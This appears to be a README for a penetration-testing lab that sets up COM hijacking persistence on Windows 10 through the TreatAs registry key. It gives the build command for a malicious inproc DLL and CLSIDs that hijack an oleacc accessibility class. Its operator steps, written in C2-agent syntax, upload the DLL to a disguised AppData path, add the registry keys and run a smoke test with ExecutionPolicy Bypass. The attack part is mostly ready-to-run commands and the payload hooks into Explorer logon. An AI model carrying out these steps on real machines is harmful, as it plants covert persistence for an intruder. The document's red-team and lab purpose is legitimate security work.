# T1546.015 — COM hijacking via TreatAs

Lab inproc for **authorized** Windows 10 work. Pair with the field note
[COM hijacking (TreatAs)](https://github.com/DonMorpheus/fieldnotes) (`docs/04-persistence/com-hijacking-treatas.md`).

This is **not** the noisy `%Temp%` + `DllMain`/`80040111` stub. That lab is a separate note.

| File | Role |
|------|------|
| `ania_treatas.c` / `ania_treatas.def` | Inproc COM server: `IClassFactory` + dummy `IUnknown`. Payload from `CreateInstance`, **not** `DllMain`. |
| `trigger_treatas.ps1` | Smoke: `CoCreate` the *hijacked* CLSID (oleacc), expect `S_OK System.__ComObject`. |

CLSID of this class (must match the registry write):

`{5E8C1A70-9B42-4D3E-A7F1-6C2D9E4B8A10}`

Hijacked (oleacc `CAccPropServicesClass`):

`{B5F8350B-0548-48B1-A6EE-88BD00B4A5E2}`

Change the staged-loader path in `spawn_once()` before you build. **No live C2 hosts in this tree.**

## Build

```bash
x86_64-w64-mingw32-gcc -shared -O2 -s \
  -o accpropmod.dll ania_treatas.c ania_treatas.def -lole32 -luuid
```

Do not commit the DLL.

## Operator steps (user token / HKCU)

Drop outside `%Temp%`. Then TreatAs only — do **not** overwrite oleacc `InprocServer32`.

```text
upload accpropmod.dll C:\Users\<user>\AppData\Local\Microsoft\Windows\Shell\accpropmod.dll
shell dir "C:\Users\<user>\AppData\Local\Microsoft\Windows\Shell\accpropmod.dll"
shell reg add "HKCU\Software\Classes\CLSID\{5E8C1A70-9B42-4D3E-A7F1-6C2D9E4B8A10}\InprocServer32" /ve /t REG_SZ /d "C:\Users\<user>\AppData\Local\Microsoft\Windows\Shell\accpropmod.dll" /f
shell reg add "HKCU\Software\Classes\CLSID\{5E8C1A70-9B42-4D3E-A7F1-6C2D9E4B8A10}\InprocServer32" /v ThreadingModel /t REG_SZ /d Both /f
shell reg add "HKCU\Software\Classes\CLSID\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E2}\TreatAs" /ve /t REG_SZ /d "{5E8C1A70-9B42-4D3E-A7F1-6C2D9E4B8A10}" /f
shell reg query "HKCU\Software\Classes\CLSID\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E2}" /s
shell reg query "HKCU\Software\Classes\CLSID\{5E8C1A70-9B42-4D3E-A7F1-6C2D9E4B8A10}" /s
```

If a previous lab left `InprocServer32` on the oleacc CLSID under HKCU, delete that overlay first or TreatAs never gets a fair test.

Smoke: `powershell -NoProfile -ExecutionPolicy Bypass -File trigger_treatas.ps1`

Expect `S_OK System.__ComObject` — **not** `0x80040111`.

Logon (Explorer) is the persist test. `CoCreate` from PowerShell is only smoke.

## Legal

Pentest labs, CTF, and systems you own or have written permission to test. You own compliance.
